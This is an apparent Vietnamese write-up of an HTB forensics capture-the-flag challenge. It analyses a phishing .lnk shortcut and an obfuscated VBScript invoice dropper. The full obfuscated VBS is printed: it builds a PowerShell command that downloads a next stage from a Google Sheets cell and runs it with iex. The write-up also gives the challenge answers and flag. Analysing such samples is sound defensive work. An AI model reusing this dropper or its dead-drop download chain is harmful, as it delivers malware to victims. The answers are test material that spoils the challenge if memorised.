---
title: "Scripts and Formulas"
description: "After the last site UNZ used to rely on for the majority of Vitalium mining ran dry, the UNZ hired a local geologist to examine possible sites that were used..."
pubDate: 2026-04-06
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** thư mục `Log` của một máy tính, một file vbs `invoice.vbs` và một shortcut `Invoice_01.lnk`
* **Description:** Sau khi mỏ cuối cùng mà UNZ dựa vào để khai thác phần lớn Vitalium bị cạn kiệt, UNZ đã thuê một nhà địa chất địa phương khảo sát các địa điểm tiềm năng từng được dùng trong quá khứ cho hoạt động khai thác phụ. Tuy nhiên, sau khi hoàn tất khảo sát và chuẩn bị nộp báo cáo, nhà địa chất này lại mất tích một cách bí ẩn! Vài tháng sau, một hóa đơn kỳ lạ liên quan đến cuộc khảo sát của ông được gửi tới Bộ phận. Vì là nhân viên mới, người thư ký không hay biết chuyện trước đây và đã mở hóa đơn đó lên. Đột nhiên, phe Arodor lại tiến rất sát đến việc dẫn đầu trong cuộc đua khai thác Vitalium! Với các file Logs từ máy tính của thư ký cùng tệp hóa đơn, hãy chỉ ra phương thức xâm nhập và cách phe Arodor đã chiếm quyền truy cập!
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### DEAD DROP RESOLVERRRR
* **Câu hỏi thứ nhất:** `What program is being copied, renamed, and what is the final name? (Eg: notepad.exe:picture.jpeg)`
   * Với file shortcut được cho, ta cần xem nó trỏ tới đâu bằng cách chạy `strings` với tham số `-e l` vì Linux sẽ bỏ qua phần dữ liệu UTF-16LE của shortcut `.lnk`:
   ```bash
   strings -e l Invoice_01.lnk 
   ```
   ![](/images/posts/scripts-and-formulas/2026-04-05_23-53.png) 
   * Ta thấy lệnh PowerShell copy file `cscript.exe` thành `calc.exe`
Đáp án là: `cscript.exe:calc.exe`

* **Câu hỏi thứ hai:** `What is the name of the function that is used for deobfuscating the strings, in the VBS script? (Eg: funcName)`
    * Câu này yêu cầu ta mở `invoice.vbs`. Mình dùng `VSCode` để mở.
    * Bên trong, ngoài các dòng chú thích vô nghĩa, có hai hàm bị obfuscate đập vào mắt mình:
 
```vb
Function ZbVxxAHCsiTnKpIJ()
        Dim yNSlalZeGAsokjsP
        Dim pJmLeYiULjageWIP
        Dim cMtARTHTmbqbxauA 
        Dim bZzPBAGNtCswuUoo
        Dim QlAtSUbRwRFNlEjX

        Dim objShell
        Set objShell = WScript.CreateObject("WScript.Shell")

        yNSlalZeGAsokjsP = LLdunAaXwVgKfowf("BcV:L\XwFiInDdDoXw7s1\9sNy4sIt9eGm") & "32" & LLdunAaXwVgKfowf("V312I\OwFiPnDdJo0wVsDp7oFw7e6r5sBhCeTl1lB\Ev81IU04") & "1.0" & LLdunAaXwVgKfowf("\9pMoBw7eTrMsDhKeVlOl1.WeMxUe")
        cMtARTHTmbqbxauA = yNSlalZeGAsokjsP & " " & LLdunAaXwVgKfowf("EK-MMe4RpHW JIb9FyG7pSZaQ6s56sYB IN-4XwMT OThL2i64dSGdEXe0CnNE 9Q-X6c4V ") & Chr(34) & LLdunAaXwVgKfowf("M0F$BWQuEKRrCBAlAY9 1JQ=65V QTL[KTCsEMKyRE4sTJ3tMY0eQAVmF9E.60Qt7KEeZTUxXD6t0LC.CF9eXAWn5HDcGMSoZOFdT2KiCQ3n0KNgFUN]5YP:3PY:BLLaQ2VsZMUcJAYi4MXiKCX.4I8gY2Ae0YItJYKsU8MtLZ9rMUZiM95nJH4gTDX(HZP[H4RsWZ7yOCKsMX2tNWIe02ZmOH8.BCVcE9SoAXHnP9QvDXJe3CJrD51t2LE]C2L:0M2:I66f616rSKCoFKXmMKAb3X9aGMSsWO4e") & "64" & LLdunAaXwVgKfowf("E1sFUtLBrDIiTXn9NgZG(ED'88") & "aHR0cHM6Ly9zaGVldHMuZ29vZ2xlYXBpcy5jb20vdjQvc3ByZWFkc2hlZXRzLzFIcEI0R3FxWXdJNlg3MXo0cDJFSzg4Rm9KanJzVzJES2JTa3gtcm81bFFRP2tleT1BSXphU3lEVXBqU2Y3UjFsMWRRb2hBNVF2OUVkeVdBM0tCT01jMFUmcmFuZ2VzPVNoZWV0MSFPMzcmaW5jbHVkZUdyaWREYXRhPXRydWU=" & LLdunAaXwVgKfowf("ECK5'1Y)44)UQ;2F$B7rNGe7AsNGpMV J2=QG XBi1BnYNv8So3XkNKe70-CGrO6e54sU8tZ9m6Le6FtI8hX1oTJdXF DD-LGuXMrUKiLC AA$CVuEBrBJl") & LLdunAaXwVgKfowf(";VQI$WN2pV0XaRDAyTQDlB8RoMOWaMQ9d71C I1G=XC1 JBM$XOFrSGBeL3Qs7HNp9ZG.DH0sOC1hQ15e8VNePHVtZ8RsMS5[") & "0" & LLdunAaXwVgKfowf("7010HGS]F6H.JTWdB0Na3CHtT27aW5W[") & "0" & LLdunAaXwVgKfowf("7Z10CS0]V4E.9H0rRO1oHJEw") & "D" & LLdunAaXwVgKfowf("YP7aQTYtE3UaYLX[") & "0" & LLdunAaXwVgKfowf("OPI0J12]JUK.TK7v7J0aRTGl9B2uFO7eV11sOEC[") & "0" & LLdunAaXwVgKfowf("VKB0X4U]VO2.ZMIf4FIoD02r82Mm5NNaNIVt2Z4tH3JeYWLd") & "V" & LLdunAaXwVgKfowf("F2aESlKEuR0e5Y;R4$UAdZIeBIcL5o51dPXeEW CK=4Q LS[M8sYHyE3s82t6YeAXmB2.12cXZo2PnZKvYEeOWrK9tQN]YQ:QQ:RZfK6rJIoQVmRRbBUa6RsHOeUZ") & "64" & LLdunAaXwVgKfowf("6934MPsZAt50rIFiUYn6Sg46(HG$JFpE7aNAyVHlL9oH0aQNdUX)VA;XK$YEmM4s59 87=PT FHnETe61wYM-SYo5Bb6VjHPe3DcHQtET 7SsQ0yIKs6Pt71eBTmJQ.7GiI5oT4.SDmUQeVDmAMoRZrUGyGAsG1tK7rM9ePMaUQmTT;YF$Z1mWTsIZ.5Ww4CrBZi1CtCNeTU(W0$0LdFXe2HcDDoBAd3HeXL,") & "0" & LLdunAaXwVgKfowf("Q8Z,409 12M$S2Zd5JAeVHYc6DNoEOCdEZZeOVB.9RYlTD3eP6HnB29g1VYtHC2hHIN)FND;20Z$KJ5mJZYsFHJ.I28p0VYo48Gs1V9i91DtEPNiLLUoP49n000 DC8=F7S") & "0" & LLdunAaXwVgKfowf("1;2$Fs1rV C=W Dn8e7wB-YoMbAjXeIc4tY SsFyAsItQeNmI.8iQoY.WsGt2rBe5aDm3rReEaBdPeArR(1nCe1wI-RoPbMjNeDcWt6 BsJy7sNt2eEm5.SiZoQ.JcKoMmYp8rWeDs6sZiWoRn0.TdPe8f6lIaYtJeXsBt2rDeHaNmF(3$NmRsO,7 M[AsQyPsKt9e7mR.Hi5oD.WcEoNmDp5rRe8sMsBi4oMn1.8cLoSmQpPrHeIsCsJi2oMnEmHo5dCeA]6:X:IdEeMcRoQmLpGr1eIs4sY)T)F;A$Md7aDtXaM F=B W$OsBrH.CrWeWaVdKtXo2eAnAd1(P)E;K$Gs7r2.2cYlZoVsEeM(O)0;I$Tm0sB.YcHlNoXs6eO(P)0;IWP$TIVd5MUaSLGtSPXa") & "|iex" & Chr(34)
        objShell.Run cMtARTHTmbqbxauA
    End Function

    Function LLdunAaXwVgKfowf(t)
        Dim msStr()
        ReDim msStr(Len(t))
        Dim jKaNZCemSwPDrmLT
        jKaNZCemSwPDrmLT = ""
        For i = 1 To UBound(msStr)
            msStr(i) = Mid(t, i, 1)
        Next
        For Each qqEPRvFjIuMSmDvM In msStr
            If qqEPRvFjIuMSmDvM = LCase(qqEPRvFjIuMSmDvM) And Not IsNumeric(qqEPRvFjIuMSmDvM) Then jKaNZCemSwPDrmLT = jKaNZCemSwPDrmLT + qqEPRvFjIuMSmDvM
        Next
        LLdunAaXwVgKfowf = jKaNZCemSwPDrmLT
    End Function
```  

   * Trong khi hàm `ZbVxxAHCsiTnKpIJ` chứa rất nhiều chuỗi và gọi `LLdunAaXwVgKfowf` để xử lý các chuỗi đó, ta xác nhận được hàm giải mã/deobfuscate là `LLdunAaXwVgKfowf`.

Đáp án là: `LLdunAaXwVgKfowf`

* **Câu hỏi thứ ba:** `What program is used for executing the next stage? `
    * Ở cuối hàm `ZbVxxAHCsiTnKpIJ`, ta thấy lệnh `iex` của PowerShell để thực thi một file ps1.
    * Vậy ta chốt được đáp án.

Vậy đáp án là: `powershell.exe`

* **Câu hỏi thứ tư:** `What is the Spreadsheet ID the malicious actor downloads the next stage from? (Eg: U3ByZWFkU2hlZXQgSUQK)`
    * Giờ ta cần deobfuscate đoạn VBScript, bắt đầu từ hàm giải mã:
       1. Nhận chuỗi `t` làm đầu vào, rồi cấp phát mảng `msStr` có đúng `Len(t)` phần tử
       2. Vòng lặp for chạy từ 1 đến hết chuỗi, gán từng ký tự vào `msStr[i]`
       3. Vòng lặp thứ hai duyệt từng ký tự trong `msStr`, nếu là chữ thường và không phải chữ số thì nối vào chuỗi mới.
    * Giờ ta dễ dàng giải mã hàm `ZbVxxAHCsiTnKpIJ` bằng cách xóa `| iex` và `WScript.Shell.Run`, thay bằng lệnh in ra màn hình `WScript.StdOut.WriteLine cMtARTHTmbqbxauA`:
    ```vb
    ' Remember to delete the invoke-request and objShell.Run cMtARTHTmbqbxauA
    ' Replace the Run line by this line
    WScript.StdOut.WriteLine cMtARTHTmbqbxauA
    ``` 
    ![](/images/posts/scripts-and-formulas/2026-04-06_00-33.png)

    * Decode chuỗi base64 ta thu được một `URL`: `https://sheets.googleapis.com/v4/spreadsheets/1HpB4GqqYwI6X71z4p2EK88FoJjrsW2DKbSkx-ro5lQQ?key=AIzaSyDUpjSf7R1l1dQohA5Qv9EdyWA3KB...&ranges=Sheet1!O37&includeGridData=true`
    * Ta xác định được Spreadsheet ID là `1HpB4GqqYwI6X71z4p2EK88FoJjrsW2DKbSkx-ro5lQQ`
Vậy đáp án là: `1HpB4GqqYwI6X71z4p2EK88FoJjrsW2DKbSkx-ro5lQQ`

* **Câu hỏi thứ năm:** `What is the Sheet Name and Cell Number that houses the payload? (Eg: Sheet1:A1)`
    * Trong cùng URL đó ta thấy `ranges=Sheet1!O37`, nên biết payload nằm ở `Sheet1:O37`.
    * Kỹ thuật này gọi là **Dead Drop Resolver:** Đây là một kỹ thuật né tránh (evasion) nâng cao, trong đó attacker lợi dụng các dịch vụ web hợp pháp, có độ tin cậy cao của bên thứ ba (như Google Sheets, Twitter, Pastebin hay GitHub) để lưu trữ payload độc hại hoặc cấu hình C2.
    * Thay vì kết nối trực tiếp tới một IP hay domain khả nghi, malware truy vấn tới một domain uy tín (`googleapis.com` trong trường hợp này). Vì hầu hết firewall doanh nghiệp và công cụ giám sát mạng đều whitelist sẵn dịch vụ của Google, traffic này hòa lẫn hoàn toàn vào hoạt động bình thường của người dùng, giúp attacker bypass thành công các lớp phát hiện ở tầng mạng.
      
Vậy đáp án là: `Sheet1:O37`

* **Câu hỏi thứ sáu:** `What is the Event ID that relates to Powershell execution? (Eg: 5991)`
    * Trong Windows Event Viewer, Event ID `4104` ghi lại đoạn code PowerShell thực tế được thực thi.
    * Bạn có thể mở file log `Microsoft-Windows-PowerShell%4Operational.evtx` để tự kiểm tra:
    ![](/images/posts/scripts-and-formulas/2026-04-06_00-55.png)
    
Vậy đáp án là: `4104`

* **Câu hỏi thứ bảy:** `In the final payload, what is the XOR Key used to decrypt the shellcode? (Eg: 1337)`
    * Vì đoạn script vừa thu được chỉ curl một payload khác từ web về, ta cần xem nó đã tải payload gì.
    * Do đã có file log nên ta dùng `chainsaw` để săn các event khả nghi:
    ![](/images/posts/scripts-and-formulas/2026-04-06_00-45_1.png) 
    ![](/images/posts/scripts-and-formulas/2026-04-06_00-45.png) 
    ![](/images/posts/scripts-and-formulas/2026-04-06_00-46.png)
Vậy đáp án là: `35`

```bash
kittne@DESKTOP-C0H1UVN:/mnt/d/sv_it/htb/Easy/Easy/Scripts and Formulas$ nc 154.57.164.67 31202

+----------------------+------------------------------------------------------------------------------------------------------------------------------------------+
|        Title         |                                                               Description                                                                |
+----------------------+------------------------------------------------------------------------------------------------------------------------------------------+
| Scripts and Formulas |                          After the last site UNZ used to rely on for the majority of Vitalium mining ran dry,                            |
|                      |                           the UNZ hired a local geologist to examine possible sites that were used in the past                           |
|                      |     for secondary mining operations. However, after finishing the examinations, and the geologist was ready to hand in his reports,      |
|                      |      he mysteriously went missing! After months, a mysterious invoice regarding his examinations was brought up to the Department.       |
|                      |                        Being new to the job, the clerk wasn't aware of the past situation and opened the Invoice.                        |
|                      |                      Now all of a sudden, the Arodor faction is really close to taking the lead on Vitalium mining!                      |
|                      | Given some Logs from the Clerk's Computer and the Invoice, pinpoint the intrusion methods used and how the Arodor faction gained access! |
+----------------------+------------------------------------------------------------------------------------------------------------------------------------------+

What program is being copied, renamed, and what is the final name? (Eg: notepad.exe:picture.jpeg)
>  cscript.exe:calc.exe
[+] Correct!

What is the name of the function that is used for deobfuscating the strings, in the VBS script? (Eg: funcName)
>   LLdunAaXwVgKfowf
[+] Correct!

What program is used for executing the next stage? (Eg: notepad.exe)
>   powershell.exe
[+] Correct!

What is the Spreadsheet ID the malicious actor downloads the next stage from? (Eg: U3ByZWFkU2hlZXQgSUQK)
>  1HpB4GqqYwI6X71z4p2EK88FoJjrsW2DKbSkx-ro5lQQ
[+] Correct!

What is the Sheet Name and Cell Number that houses the payload? (Eg: Sheet1:A1)
>   Sheet1:O37
[+] Correct!

What is the Event ID that relates to Powershell execution? (Eg: 5991)
>  4104
[+] Correct!

In the final payload, what is the XOR Key used to decrypt the shellcode? (Eg: 1337)
>  35
[+] Correct!

[+] Here is the flag: HTB{GSH33ts_4nd_str4ng3_f0rmula3_1s_4_g00d_w4y_f0r_byp4ss1ng_f1r3w4lls!!}
```

## 3. Solution
1. **Kết quả:** Flag là `HTB{GSH33ts_4nd_str4ng3_f0rmula3_1s_4_g00d_w4y_f0r_byp4ss1ng_f1r3w4lls!!}`
